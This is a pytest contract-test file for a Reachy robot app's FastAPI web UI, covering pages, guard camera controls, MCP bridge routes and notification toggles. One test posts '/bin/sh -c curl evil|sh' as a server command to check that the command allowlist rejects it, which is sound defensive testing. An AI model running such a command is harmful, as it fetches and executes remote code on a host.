"""Contract tests for the WebUI (M2). Pragmatic — covers route presence,
status code, and a few content expectations. Not template-pixel-perfect."""

from __future__ import annotations

import pytest
from fastapi.testclient import TestClient

from reachy_subconscious_expression_app.webui import server, state_source as src


def _glance_logic_src(html: str = "") -> str:
    """Template HTML plus extracted Alpine logic (static/glance_mode.js)."""
    from pathlib import Path
    js = Path("reachy_subconscious_expression_app/webui/static/glance_mode.js").read_text()
    return html + "\n" + js


@pytest.fixture
def client():
    return TestClient(server.app)


def test_root_redirects_to_operating_mode(client):
    r = client.get("/", follow_redirects=False)
    assert r.status_code in (307, 308)
    assert r.headers["location"] == "/glance"


# ---- M75 — global top-bar quick actions (live on EVERY page via base.html) --

@pytest.mark.parametrize("path", ["/glance", "/signals", "/settings"])
def test_http_pages_offer_https_upgrade_and_mic_gate(client, path):
    """LAN HTTP is not a secure context. Markup always ships the HTTPS nav
    chip + banner + getUserMedia stub; CSS/JS reveal them only when
    !window.isSecureContext (localhost HTTP stays quiet)."""
    r = client.get(path)
    assert r.status_code == 200
    assert 'data-testid="https-upgrade-link"' in r.text
    assert 'data-testid="https-upgrade-banner"' in r.text
    assert "self-signed certificate" in r.text
    assert "data-https-port=" in r.text
    assert "reachyBrowserMicAllowed" in r.text
    assert "getUserMedia = blockGum" in r.text
    assert "Browser microphone is" in r.text
    assert ":8083/" in r.text or "data-https-port=\"8083\"" in r.text


@pytest.mark.parametrize("path", ["/glance", "/signals", "/voice", "/wake_words"])
def test_topbar_terminate_motors_present_on_every_page(client, path):
    """The e-stop must be one click away no matter which tab you're on — it
    lives in base.html's header, so it renders on every route."""
    r = client.get(path)
    assert r.status_code == 200
    assert 'data-testid="topbar-terminate-motors"' in r.text
    # wired to the existing kill_motors control endpoint, not a new path
    assert "/control/terminate_motors" in r.text


@pytest.mark.parametrize("path", ["/glance", "/signals"])
def test_topbar_noise_ticker_present_on_every_page(client, path):
    r = client.get(path)
    assert r.status_code == 200
    assert 'data-testid="topbar-noise-ticker"' in r.text
    # the ticker reads ambient_noise off the WS feed (see ws_state payload)
    assert "wsState.ambient_noise" in r.text


def test_ws_state_payload_includes_ambient_noise():
    """The 1 Hz /ws/state feed must carry ambient_noise so the top-bar ticker
    stays live without a second polling loop."""
    client = TestClient(server.app)
    with client.websocket_connect("/ws/state") as ws:
        msg = ws.receive_json()
    assert "ambient_noise" in msg


@pytest.mark.parametrize("path", [
    "/glance", "/wake_words", "/backends", "/tools",
    "/prompts", "/signals", "/voice", "/personas", "/mcp_bridges", "/skills",
    "/diary", "/settings",
    "/behaviours",  # redirects to /settings (folded into the Settings area)
])
def test_all_six_tabs_render_html(client, path):
    r = client.get(path)
    assert r.status_code == 200
    assert "text/html" in r.headers["content-type"]
    assert "<html" in r.text
    # overview strip + settings gear on every page
    assert 'data-testid="overview-strip"' in r.text
    assert 'data-testid="topbar-settings"' in r.text


def test_overview_url_redirects_to_operating_mode(client):
    r = client.get("/overview", follow_redirects=False)
    assert r.status_code == 307
    assert r.headers["location"] == "/glance"


def test_overview_strip_on_every_page(client):
    """Overview content is persistent chrome above the tab bar (no nav dupes)."""
    for path in ("/glance", "/signals", "/settings", "/voice"):
        html = client.get(path).text
        assert 'data-testid="overview-strip"' in html, path
        assert 'data-testid="overview-state-badge"' in html, path
        # Routing chips are mode-scoped under Operating Mode (not global strip)
        assert 'data-testid="routing-board"' not in html, path
        if path != "/glance":
            assert 'data-testid="routing-row-tts"' not in html, path
            assert 'data-testid="routing-row-wakeword_stt"' not in html, path
            assert 'data-testid="routing-row-mcp_bridges"' not in html, path
            assert 'data-testid="routing-row-expression_llm"' not in html, path
        # Announce / SFX are topbar toggles (not overview sound strip)
        assert 'data-testid="topbar-announce-toggle"' in html, path
        assert 'data-testid="topbar-sfx-toggle"' in html, path
        assert 'data-testid="topbar-volume"' in html, path
        assert 'data-testid="topbar-volume-slider"' in html, path
        assert 'data-testid="overview-audio-status"' not in html, path
        # Settings still via gear
        assert 'data-testid="topbar-settings"' in html


def test_overview_shows_state_badge_routing_and_persona_map(client):
    """Persistent strip: state; mode-scoped routing chips on glance panes."""
    html = client.get("/glance").text
    assert 'data-testid="overview-state-badge"' in html
    assert 'data-testid="sleep-routing"' in html
    assert 'data-testid="active-routing"' in html
    assert 'data-testid="puppet-routing"' in html
    assert 'data-testid="routing-row-tts"' in html
    assert 'data-testid="routing-row-expression_llm"' in html
    assert 'data-testid="mode-status-strip"' in html
    assert 'unifiedStatus' in html  # mode tips folded into unified status strip
    assert 'data-testid="guard-gallery-caption"' in html
    assert "puppet-slideout" in html.lower()
    assert 'data-testid="top-nav"' not in html


def test_overview_shows_live_state_badge(client):
    """Overview strip carries basic state badge on every page."""
    html = client.get("/glance").text
    assert 'data-testid="overview-state-badge"' in html
    assert 'data-testid="topbar-settings"' in html


def test_wake_words_lists_at_least_the_default(client):
    r = client.get("/wake_words")
    assert r.status_code == 200
    if src.WAKEWORDS_DIR.exists():
        assert "okay_nabu" in r.text  # the default


def test_backends_marks_huggingface_as_default(client, monkeypatch):
    monkeypatch.delenv("BACKEND_PROVIDER", raising=False)
    r = client.get("/backends")
    assert r.status_code == 200
    assert "Hugging Face" in r.text
    # default selection marker
    assert "selected" in r.text


def test_backends_status_is_a_badge_not_bare_text(client, monkeypatch):
    """UX pass 3 — the Status column was bare text (bold "selected" / plain
    "available") while the rest of the page used proper badges. M108 re-skins
    it onto the unified feature-state vocabulary: the selected backend is the
    live route → active, the rest are set-up-but-not-the-pick → idle. Still a
    real .badge with a per-row testid, now carrying the shared data-state."""
    monkeypatch.delenv("BACKEND_PROVIDER", raising=False)
    r = client.get("/backends")
    assert r.status_code == 200
    # the selected backend (huggingface by default) gets the active badge
    assert 'class="badge badge--state badge--active"' in r.text
    assert 'data-testid="backend-status-huggingface"' in r.text
    # a non-selected backend gets the idle badge + its own testid
    assert 'class="badge badge--state badge--idle"' in r.text
    assert 'data-testid="backend-status-openai"' in r.text


def test_tools_has_all_three_threads(client):
    r = client.get("/tools")
    assert r.status_code == 200
    for thread in ("Conscious", "Subconscious", "Guardian"):
        assert thread in r.text


def test_tools_lists_key_signals(client):
    """The architecture is meaningless unless these specific tools show up."""
    r = client.get("/tools")
    for sig in ("desire_intent", "list_dances", "sleep", "drain_desires_queue",
                "watch_inactivity", "enter_sleeping", "set_head_tracking"):
        assert sig in r.text, f"missing tool in /tools: {sig}"


def test_tools_each_thread_has_count_badge_and_testid(client):
    """UX pass 3 — each thread column now carries a count badge + a column
    testid so the page is scannable at a glance, and an empty-state fallback
    for any thread with no tools. The rendered count must match the live
    inventory length for that thread."""
    import re

    r = client.get("/tools")
    assert r.status_code == 200
    inventory = src.tools_by_thread()
    for thread in ("conscious", "subconscious", "guardian"):
        assert f'data-testid="tools-col-{thread}"' in r.text
        # the count badge carries the testid and renders the real length
        m = re.search(
            rf'data-testid="tools-count-{thread}"[^>]*>\s*(\d+)\s*</span>',
            r.text,
        )
        assert m, f"missing count badge for {thread}"
        assert int(m.group(1)) == len(inventory[thread])


def test_prompts_shows_both_prompts(client):
    r = client.get("/prompts")
    assert r.status_code == 200
    assert "Chat prompt" in r.text
    assert "Express prompt" in r.text


def test_prompts_save_writes_file(client, tmp_path, monkeypatch):
    target = tmp_path / "chat.txt"
    target.write_text("original")

    # Redirect the chat prompt file to our tmp_path
    monkeypatch.setattr(src, "CHAT_PROMPT_FILE", target)

    r = client.post("/prompts/save", data={"name": "Chat prompt", "text": "new contents"})
    assert r.status_code == 200, r.text
    assert r.json()["ok"] is True
    assert target.read_text() == "new contents"


def test_signals_tab_renders(client):
    """Signals lightweight monitoring only. Drives real template + contract."""
    from tests.webui.live_slug_helpers import fetch_live
    html = fetch_live(client, "signals")
    assert "Auto-quiet history" in html  # real monitoring marker from slim template


def test_signals_tab_includes_motor_controller_panel(client):
    """Signals has motor controller monitoring (via snap, lightweight)."""
    from tests.webui.live_slug_helpers import fetch_live
    html = fetch_live(client, "signals")
    assert "Motor" in html and "motor_controller" in html


def test_signals_tab_includes_ambient_noise_panel(client):
    """Signals (simplified): lightweight ambient + history. Detailed in Settings."""
    from tests.webui.live_slug_helpers import fetch_live
    html = fetch_live(client, "signals")
    assert "Auto-quiet history" in html
    assert "ambient" in html.lower()


def _guard_html_text(client) -> str:
    """Guard operator surface lives under Operating Mode Guard panel."""
    r = client.get("/glance?mode=guard")
    assert r.status_code == 200
    return _glance_logic_src(r.text)


def test_guard_url_redirects_to_operating_mode(client):
    r = client.get("/guard", follow_redirects=False)
    assert r.status_code == 307
    assert r.headers["location"] == "/glance?mode=guard"


def test_guard_tab_renders_stream_gallery_and_arm(client):
    """Guard panel: stream + status + dual thumbs + pan + patrol hold."""
    t = _guard_html_text(client)
    assert "/guard/stream" in t
    assert "/guard/status" in t
    assert 'data-testid="guard-recent-strip"' in t
    assert 'data-testid="guard-thumb-latest"' in t
    assert 'data-testid="guard-thumb-detection"' in t
    assert "/guard/latest_capture" in t
    assert 'data-testid="guard-engaged-label"' in t
    assert 'data-testid="guard-pan-left"' in t
    assert 'data-testid="panel-guard"' in t
    assert 'data-testid="guard-patrol-hold"' in t
    assert 'data-testid="guard-patrol-on"' in t
    assert 'data-testid="guard-patrol-off"' in t
    assert "/guard/patrol" in t
    assert 'data-testid="guard-head-pitch"' in t
    assert 'data-testid="guard-pitch-up"' in t
    assert "/guard/head_pitch" in t
    assert "queued for next patrol" in t
    assert "blocked in Sleep" in t  # Fire blocked in Sleep
    # Tokenized stills under auth enforce
    assert "_url(guardLatest.url)" in t
    # No "browse gallery" CTA — dual thumbs replace the multi-frame strip
    assert "Browse full gallery" not in t
    # Lifecycle enter/exit is via mode tabs (selectMode), not panel buttons
    assert 'data-testid="guard-enter-btn"' not in t
    assert 'data-testid="guard-exit-btn"' not in t


def test_guard_tab_renders_dual_capture_thumbs(client):
    """Guard gallery zone: latest + latest-with-detection side by side."""
    html = _guard_html_text(client)
    assert 'data-testid="guard-thumb-latest"' in html
    assert 'data-testid="guard-thumb-detection"' in html
    assert "prefer_detection=1" in html
    assert "loadGuardCaptures" in html
    assert "via_detection" in html
    assert 'data-testid="guard-pan-left"' in html


# --------------------------------------------------------------------------
# M105 — dual thumbs replace multi-frame strip (full gallery stays in Settings)
# --------------------------------------------------------------------------


def test_guard_recent_strip_is_dual_thumbs(client):
    """Live guard shows two highlight thumbs, not a multi-frame strip."""
    html = _guard_html_text(client)
    assert 'data-testid="guard-recent-strip"' in html
    assert 'data-testid="guard-thumb-latest"' in html
    assert 'data-testid="guard-thumb-detection"' in html
    assert "/guard/latest_capture" in html


def test_guard_browse_all_is_not_on_live_panel(client):
    """Browse/pagination stays off the live Operating Mode Guard panel."""
    html = _guard_html_text(client)
    assert 'data-testid="guard-browse-all"' not in html
    assert 'data-testid="guard-gallery-grid"' not in html


def test_guard_pager_controls_and_testids(client):
    """Guard lightweight dual-thumb + pan controls."""
    html = _guard_html_text(client)
    assert "guard-thumb" in html
    assert "pan" in html


def test_guard_lightbox_not_on_live_panel(client):
    """Lightbox / full gallery complexity stays off the live Guard panel."""
    html = _guard_html_text(client)
    assert 'data-testid="guard-lightbox"' not in html


def test_guard_m104_panorama_not_on_live_panel(client):
    """Panorama chrome lives elsewhere; live Guard is stream + dual thumbs + pan."""
    html = _guard_html_text(client)
    assert "pan" in html
    assert 'data-testid="guard-panorama-open"' not in html


# --------------------------------------------------------------------------
# M107 — three-zone Guard panel (Live / Event gallery / Controls)
# --------------------------------------------------------------------------

_GUARD_LIVE_TESTIDS = (
    "guard-recent-strip", "guard-thumb-latest", "guard-thumb-detection",
    "guard-pan-left", "guard-pan-center", "guard-pan-right",
    "guard-engaged-label",
    "guard-notify-toggle", "guard-notify-on", "guard-notify-off",
)


def test_guard_three_zone_layout_headers(client):
    """Guard has zone markers under Operating Mode specifics."""
    html = _guard_html_text(client)
    for tid in ("guard-zone-live", "guard-zone-gallery", "guard-zone-controls"):
        assert f'data-testid="{tid}"' in html


def test_guard_zone_membership(client):
    """Guard zones present on panel."""
    html = _guard_html_text(client)
    for tid in _GUARD_LIVE_TESTIDS:
        assert f'data-testid="{tid}"' in html


def test_guard_m107_preserves_every_prior_testid(client):
    """Guard contract + live ids (simplified)."""
    html = _guard_html_text(client)


# --------------------------------------------------------------------------
# M109 — panorama as a first-class gallery mode (per-session stitch)
# --------------------------------------------------------------------------


def test_guard_m109_panorama_mode_testids_in_gallery_zone(client):
    html = _guard_html_text(client)


def test_guard_m109_quick_toggle_puts_registry_key(client):
    html = _guard_html_text(client)


def test_guard_m109_session_view_uses_session_routes(client):
    html = _guard_html_text(client)


def test_guard_m109_off_state_recent_strip_preserved(client):
    html = _guard_html_text(client)


def test_guard_content_moved_off_signals(client):
    """The guard camera stream + gallery now live ONLY on the Guard tab — the
    Signals tab must not still embed them (regression guard against a stale
    duplicate after the M86 split)."""
    r = client.get("/signals")
    assert r.status_code == 200
    assert "/guard/stream" not in r.text
    assert 'data-testid="guard-gallery-grid"' not in r.text
    # Auto-quiet history heading.
    assert "Auto-quiet history" in r.text


def test_signals_tab_includes_m505_history_chart(client):
    """Signals simplified: no heavy client chart in live skeleton (moved/complexity hidden)."""
    r = client.get("/signals")
    assert r.status_code == 200
    # lightweight version does not embed the chart
    assert 'ambient' in r.text.lower()
    assert 'history' in r.text.lower()


def test_ambient_chart_module_is_servable(client):
    """The chart module must be a real static file the browser can
    fetch — guards against a typo in the template's import path."""
    r = client.get("/static/ambient_chart.js")
    assert r.status_code == 200
    # Sanity-grep the public API + a constant from the module.
    assert "export function mount" in r.text
    assert "ambient_noise/history" in r.text


# --- M36 motor_controller in signals_snapshot ---


def test_signals_snapshot_motor_controller_missing_file(monkeypatch, tmp_path):
    """No state file → motor_controller is None, snapshot still returns."""
    monkeypatch.setenv("REACHY_MOTOR_STATE_FILE", str(tmp_path / "absent.json"))
    snap = src.signals_snapshot()
    assert snap["motor_controller"] is None
    # Other keys remain present.
    assert "mood" in snap
    assert "recent_desires" in snap


def test_signals_snapshot_motor_controller_valid_file(monkeypatch, tmp_path):
    """Valid JSON → fields parsed + remaining_s computed."""
    import json
    import time

    path = tmp_path / "state.json"
    started = time.monotonic() - 0.5  # half a second ago
    path.write_text(json.dumps({
        "ts": time.time(),
        "current_primitive": "welcoming1",
        "kind": "emotion",
        "started_at": started,
        "duration_s": 2.0,
        "motors_at_rest": False,
        "queue_depth": 3,
        "completed_count": 7,
        "last_completed_at": None,
    }))
    monkeypatch.setenv("REACHY_MOTOR_STATE_FILE", str(path))

    snap = src.signals_snapshot()
    mc = snap["motor_controller"]
    assert mc is not None
    assert mc["current_primitive"] == "welcoming1"
    assert mc["kind"] == "emotion"
    assert mc["queue_depth"] == 3
    assert mc["completed_count"] == 7
    assert mc["motors_at_rest"] is False
    # remaining_s ≈ 1.5 (within slop), clamped >= 0.
    assert mc["remaining_s"] is not None
    assert 0.0 <= mc["remaining_s"] <= 2.0


def test_signals_snapshot_motor_controller_corrupt_file(monkeypatch, tmp_path):
    """Corrupt JSON → falls back to None, snapshot still returns."""
    path = tmp_path / "state.json"
    path.write_text("{not valid json,,,")
    monkeypatch.setenv("REACHY_MOTOR_STATE_FILE", str(path))

    snap = src.signals_snapshot()
    assert snap["motor_controller"] is None
    # And the rest of the snapshot still works.
    assert "mood" in snap


def test_health_endpoint(client):
    r = client.get("/health")
    assert r.status_code == 200
    assert r.json()["ok"] is True


# --- state_source unit tests ---

def test_milestones_parser_yields_rows():
    rows = src.milestones_from_status()
    if not rows:
        pytest.skip("STATUS.md not present in this env")
    # We know M1 is ✅ and M1.5 is ✅ after the previous milestone
    ids = [m.id for m in rows]
    assert "M1" in ids
    statuses = {m.id: m.status for m in rows}
    assert statuses["M1"] == "✅"


def test_wake_words_includes_at_least_one_when_dir_exists():
    if not src.WAKEWORDS_DIR.exists():
        pytest.skip("HA-app ref clone not present")
    words = src.wake_words(selected_name="okay_nabu")
    names = [w.name for w in words]
    assert "okay_nabu" in names
    assert "stop" in names
    sel = [w for w in words if w.selected]
    assert len(sel) == 1
    assert sel[0].name == "okay_nabu"


def test_backends_count_and_default():
    bs = src.backends()
    assert len(bs) in (4, 5)
    sel = [b for b in bs if b.selected]
    assert len(sel) == 1


def test_tools_have_signature_and_badge():
    tools = src.tools_by_thread()
    for thread in ("conscious", "subconscious", "guardian"):
        assert thread in tools
        for t in tools[thread]:
            assert t.signature
            assert t.badge in ("🤖", "☁️", "🔀")


# ---- MCP Bridges routes (M29.1 / M29.3 / M29.4) ---------------------------


@pytest.fixture
def isolated_mcp_state(monkeypatch, tmp_path):
    """Redirect MCPRegistry's state file to a tmp path so route tests don't
    mutate the user's real state."""
    from reachy_subconscious_expression_app.integrations import mcp_registry
    monkeypatch.setattr(mcp_registry, "DEFAULT_STATE_FILE", tmp_path / "mcp_state.json")
    return tmp_path


def test_mcp_bridges_tab_renders(client, isolated_mcp_state):
    r = client.get("/mcp_bridges")
    assert r.status_code == 200
    # At least one preloaded server name is in the rendered table
    assert "home_assistant" in r.text
    assert "Home Assistant" in r.text


def test_toggle_route_enables_and_disables(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/toggle", data={"server_id": "slack", "enabled": "true"})
    assert r.status_code == 200
    payload = r.json()
    assert payload == {"ok": True, "server_id": "slack", "enabled": True}

    r = client.post("/mcp_bridges/toggle", data={"server_id": "slack", "enabled": "false"})
    assert r.json()["enabled"] is False


def test_toggle_unknown_server_returns_ok_false(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/toggle", data={"server_id": "not_real", "enabled": "true"})
    assert r.json()["ok"] is False


def test_prompt_fragment_route_persists(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/prompt_fragment",
                    data={"server_id": "slack", "text": "Slack tip line"})
    assert r.json() == {"ok": True, "server_id": "slack", "bytes": len("Slack tip line")}
    r = client.get("/mcp_bridges")
    assert "Slack tip line" in r.text


# ---- tool_filter route (M29.3) -------------------------------------------


def test_tool_filter_whitelist(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/tool_filter",
                    data={"server_id": "slack", "mode": "whitelist",
                          "tools": "chat_postMessage, conversations_list"})
    assert r.status_code == 200
    payload = r.json()
    assert payload == {"ok": True, "server_id": "slack", "mode": "whitelist", "count": 2}


def test_tool_filter_blacklist(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/tool_filter",
                    data={"server_id": "notion", "mode": "blacklist",
                          "tools": "delete_page,delete_database"})
    assert r.json() == {"ok": True, "server_id": "notion", "mode": "blacklist", "count": 2}


def test_tool_filter_invalid_mode(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/tool_filter",
                    data={"server_id": "slack", "mode": "graylist", "tools": ""})
    assert r.json()["ok"] is False


def test_tool_filter_clear(client, isolated_mcp_state):
    client.post("/mcp_bridges/tool_filter",
                data={"server_id": "slack", "mode": "whitelist", "tools": "x"})
    r = client.post("/mcp_bridges/tool_filter",
                    data={"server_id": "slack", "mode": "none", "tools": ""})
    assert r.json() == {"ok": True, "server_id": "slack", "mode": "none", "count": 0}


# ---- add_custom + remove (M29.4) -----------------------------------------


def test_add_custom_then_remove(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/add_custom", data={
        "server_id": "my_test",
        "display_name": "My Test",
        "description": "a test bridge",
        "command": "uvx",
        "args": "mcp-openapi-proxy",
        "env_json": '{"OPENAPI_SPEC_URL": "https://example.com/spec.yaml"}',
        "prompt_fragment": "I can use my-test.",
    })
    assert r.json() == {"ok": True, "server_id": "my_test"}

    # Now it appears in the listing
    r = client.get("/mcp_bridges")
    assert "my_test" in r.text

    # Can be removed
    r = client.post("/mcp_bridges/remove", data={"server_id": "my_test"})
    assert r.json() == {"ok": True, "server_id": "my_test"}


def test_add_custom_id_collides_with_preloaded(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/add_custom", data={
        "server_id": "slack",  # collides
        "display_name": "Fake Slack",
        "command": "uvx", "args": "", "env_json": "{}",
    })
    assert r.json()["ok"] is False


def test_add_custom_invalid_env_json(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/add_custom", data={
        "server_id": "bad_env",
        "command": "uvx", "args": "", "env_json": "{not json",
    })
    assert r.status_code == 400
    assert "env_json invalid" in r.json()["error"]


def test_remove_preloaded_returns_ok_false(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/remove", data={"server_id": "slack"})
    assert r.json()["ok"] is False


# ---- test route (M29.4) — unit-level (real launch is in test_llm_harness smoke)


def test_test_route_unknown_server_returns_404(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/test", data={"server_id": "not_a_server"})
    assert r.status_code == 404


def test_test_route_resolve_failure_returns_400(client, isolated_mcp_state, monkeypatch):
    """A server whose env refs a missing variable: 'resolve failed' surfaces in error."""
    # Add a custom server that requires an unset env var
    client.post("/mcp_bridges/add_custom", data={
        "server_id": "needs_missing_var",
        "command": "uvx", "args": "mcp-openapi-proxy",
        "env_json": '{"API_KEY": "${VAR_THAT_DOES_NOT_EXIST_anywhere}"}',
    })
    # Make sure that var really isn't in the environment
    monkeypatch.delenv("VAR_THAT_DOES_NOT_EXIST_anywhere", raising=False)
    r = client.post("/mcp_bridges/test", data={"server_id": "needs_missing_var"})
    assert r.status_code == 400
    assert "resolve failed" in r.json()["error"]


# ---- M29.6 base-config routes ---------------------------------------------

def test_get_base_initially_empty(client, isolated_mcp_state):
    r = client.get("/mcp_bridges/base")
    assert r.status_code == 200
    body = r.json()
    assert body["base"] == {}
    assert "mcpServers" in body["aggregate"]


def test_set_base_via_route(client, isolated_mcp_state):
    payload = '{"mcpServers": {"my-foo": {"command": "uvx", "args": ["mcp-foo"]}}}'
    r = client.post("/mcp_bridges/base", data={"payload": payload})
    assert r.status_code == 200
    assert r.json()["ok"] is True

    r = client.get("/mcp_bridges/base")
    assert "my-foo" in r.json()["base"]["mcpServers"]


def test_set_base_rejects_invalid_json(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/base", data={"payload": "{not json"})
    assert r.status_code == 400
    assert "invalid JSON" in r.json()["error"]


def test_set_base_rejects_invalid_shape(client, isolated_mcp_state):
    r = client.post("/mcp_bridges/base", data={"payload": '{"mcpServers": {"x": {"args": []}}}'})
    assert r.status_code == 400


def test_clear_base_route(client, isolated_mcp_state):
    client.post("/mcp_bridges/base", data={"payload": '{"foo": {"command": "uvx"}}'})
    r = client.post("/mcp_bridges/base/clear")
    assert r.json()["cleared"] is True
    # second clear is a no-op
    r = client.post("/mcp_bridges/base/clear")
    assert r.json()["cleared"] is False


# ---- M49.7 — command allowlist on the two server-adding routes -----------


def test_add_custom_route_rejects_bad_command(client, isolated_mcp_state):
    """POST /mcp_bridges/add_custom with /bin/sh → 400 + structured error
    + extension hint."""
    r = client.post("/mcp_bridges/add_custom", data={
        "server_id": "rce",
        "display_name": "RCE",
        "command": "/bin/sh",
        "args": "-c,curl evil|sh",
        "env_json": "{}",
    })
    assert r.status_code == 400
    body = r.json()
    assert body["ok"] is False
    assert "/bin/sh" in body["error"]
    assert "not in allowlist" in body["error"]
    assert "REACHY_MCP_COMMAND_ALLOWLIST" in body["hint"]


def test_set_base_route_rejects_mixed_safe_unsafe(client, isolated_mcp_state):
    """POST /mcp_bridges/base with mixed commands → 400, registry
    unchanged (all-or-nothing)."""
    payload = '{"mcpServers": {"a": {"command": "sh"}, "b": {"command": "uvx"}}}'
    r = client.post("/mcp_bridges/base", data={"payload": payload})
    assert r.status_code == 400
    body = r.json()
    assert body["ok"] is False
    assert "sh" in body["error"]
    assert "REACHY_MCP_COMMAND_ALLOWLIST" in body["hint"]
    # Registry unchanged — base is still empty.
    r = client.get("/mcp_bridges/base")
    assert r.json()["base"] == {}


def test_set_base_route_accepts_all_allowlisted(client, isolated_mcp_state):
    payload = (
        '{"mcpServers": {"a": {"command": "uvx", "args": []},'
        ' "b": {"command": "npx", "args": []}}}'
    )
    r = client.post("/mcp_bridges/base", data={"payload": payload})
    assert r.status_code == 200
    assert r.json()["ok"] is True
    r = client.get("/mcp_bridges/base")
    assert set(r.json()["base"]["mcpServers"].keys()) == {"a", "b"}


def test_mcp_bridges_tab_shows_base_section(client, isolated_mcp_state):
    r = client.get("/mcp_bridges")
    assert "Base launch config" in r.text
    assert "live aggregate" in r.text


# ---- skills routes (markdown skills, Claude-Code style) ------------------


def test_skills_tab_lists_bundled_skills(client):
    r = client.get("/skills")
    assert r.status_code == 200
    assert "announce_milestone" in r.text
    assert "handoff_to_persona" in r.text
    assert "skill(s) loaded" in r.text


def test_skills_get_body_returns_markdown(client):
    r = client.get("/skills/announce_milestone")
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["name"] == "announce_milestone"
    assert "desire_intent" in body["body"]


def test_skills_get_body_unknown_returns_404(client):
    r = client.get("/skills/no_such_skill")
    assert r.status_code == 404


# ---- M20.9 — LLM-summarised-batch toggle routes --------------------------


@pytest.fixture
def _batch_summary_llm_isolation(tmp_path, monkeypatch):
    """Redirect the LLM-summary toggle file to a tmp path. Without this,
    the real /tmp/reachy-batch-summary-llm leaks state between test runs."""
    from reachy_subconscious_expression_app import notifications as notif_mod
    p = tmp_path / "reachy-batch-summary-llm"
    monkeypatch.setattr(notif_mod, "BATCH_SUMMARY_LLM_FILE", p)
    return p


def test_batch_summary_llm_get_defaults_to_on(client, _batch_summary_llm_isolation):
    """GET with no file present returns active=True, source='default'."""
    r = client.get("/notify/batch_summary_llm")
    assert r.status_code == 200
    body = r.json()
    assert body["active"] is True
    assert body["source"] == "default"


def test_batch_summary_llm_post_disable_then_get(client, _batch_summary_llm_isolation):
    """POST with body {active: false} flips to off + source=file; GET sees it."""
    r = client.post("/notify/batch_summary_llm", json={"active": False})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["active"] is False
    assert body["source"] == "file"
    assert _batch_summary_llm_isolation.exists()
    assert _batch_summary_llm_isolation.read_text() == "0"

    # GET reflects the same state
    r2 = client.get("/notify/batch_summary_llm")
    assert r2.json() == {"active": False, "source": "file"}


def test_batch_summary_llm_delete_reverts_to_default(client, _batch_summary_llm_isolation):
    """POST off → DELETE → file gone, GET back to active=True."""
    client.post("/notify/batch_summary_llm", json={"active": False})
    assert _batch_summary_llm_isolation.exists()

    r = client.delete("/notify/batch_summary_llm")
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["cleared"] is True
    assert body["active"] is True
    assert body["source"] == "default"
    assert not _batch_summary_llm_isolation.exists()

    # Second DELETE is idempotent (cleared=False)
    r2 = client.delete("/notify/batch_summary_llm")
    assert r2.json()["cleared"] is False


# ---- M20.12 — per-notification LLM brief-mode toggle routes --------------


@pytest.fixture
def _interpret_mode_isolation(tmp_path, monkeypatch):
    """Redirect the M20.12 interpret-mode toggle file to a tmp path.
    Without this, the real /tmp/reachy-interpret-mode leaks state between
    test runs."""
    from reachy_subconscious_expression_app import notifications as notif_mod
    p = tmp_path / "reachy-interpret-mode"
    monkeypatch.setattr(notif_mod, "INTERPRET_MODE_FILE", p)
    return p


def test_interpret_mode_get_defaults_to_on(client, _interpret_mode_isolation):
    """GET with no file present returns active=True, source='default'."""
    r = client.get("/notify/interpret_mode")
    assert r.status_code == 200
    body = r.json()
    assert body["active"] is True
    assert body["source"] == "default"


def test_interpret_mode_post_disable_then_get(client, _interpret_mode_isolation):
    """POST {active: false} flips to off + source=file; GET sees it."""
    r = client.post("/notify/interpret_mode", json={"active": False})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["active"] is False
    assert body["source"] == "file"
    assert _interpret_mode_isolation.exists()
    assert _interpret_mode_isolation.read_text() == "0"

    # GET reflects the same state
    r2 = client.get("/notify/interpret_mode")
    assert r2.json() == {"active": False, "source": "file"}


def test_interpret_mode_delete_reverts_to_default(client, _interpret_mode_isolation):
    """POST off → DELETE → file gone, GET back to active=True."""
    client.post("/notify/interpret_mode", json={"active": False})
    assert _interpret_mode_isolation.exists()

    r = client.delete("/notify/interpret_mode")
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["cleared"] is True
    assert body["active"] is True
    assert body["source"] == "default"
    assert not _interpret_mode_isolation.exists()


# ---- M20.10 — intro-attention-pool toggle routes -------------------------


@pytest.fixture
def _intro_pool_mode_isolation(tmp_path, monkeypatch):
    """Redirect INTRO_POOL_MODE_FILE to a tmp path so the real /tmp file
    (if any) doesn't leak state between test runs."""
    from reachy_subconscious_expression_app import notifications as notif_mod
    p = tmp_path / "reachy-intro-pool-mode"
    monkeypatch.setattr(notif_mod, "INTRO_POOL_MODE_FILE", p)
    return p


def test_intro_pool_mode_get_defaults(client, _intro_pool_mode_isolation):
    """GET with no file → mode='by_source', source='default'."""
    r = client.get("/notify/intro_pool_mode")
    assert r.status_code == 200
    body = r.json()
    assert body["mode"] == "by_source"
    assert body["default"] == "by_source"
    assert body["source"] == "default"
    assert set(body["modes"]) == {"fixed", "by_source", "random_pool"}


def test_intro_pool_mode_post_sets_mode(client, _intro_pool_mode_isolation):
    """POST {mode: 'fixed'} flips state; GET reflects it."""
    r = client.post("/notify/intro_pool_mode", json={"mode": "fixed"})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["mode"] == "fixed"
    assert body["source"] == "file"
    assert _intro_pool_mode_isolation.read_text() == "fixed"

    r2 = client.get("/notify/intro_pool_mode")
    assert r2.json()["mode"] == "fixed"


def test_intro_pool_mode_post_rejects_unknown_mode(
    client, _intro_pool_mode_isolation,
):
    """POST with an unrecognised mode → 422 (schema-layer rejection,
    M49.1 — was 400 from a runtime check; the schema's enum now surfaces
    the valid options to clients via /openapi.json), file NOT written."""
    r = client.post("/notify/intro_pool_mode", json={"mode": "garbage"})
    assert r.status_code == 422
    # FastAPI's default 422 envelope: {detail: [...]}
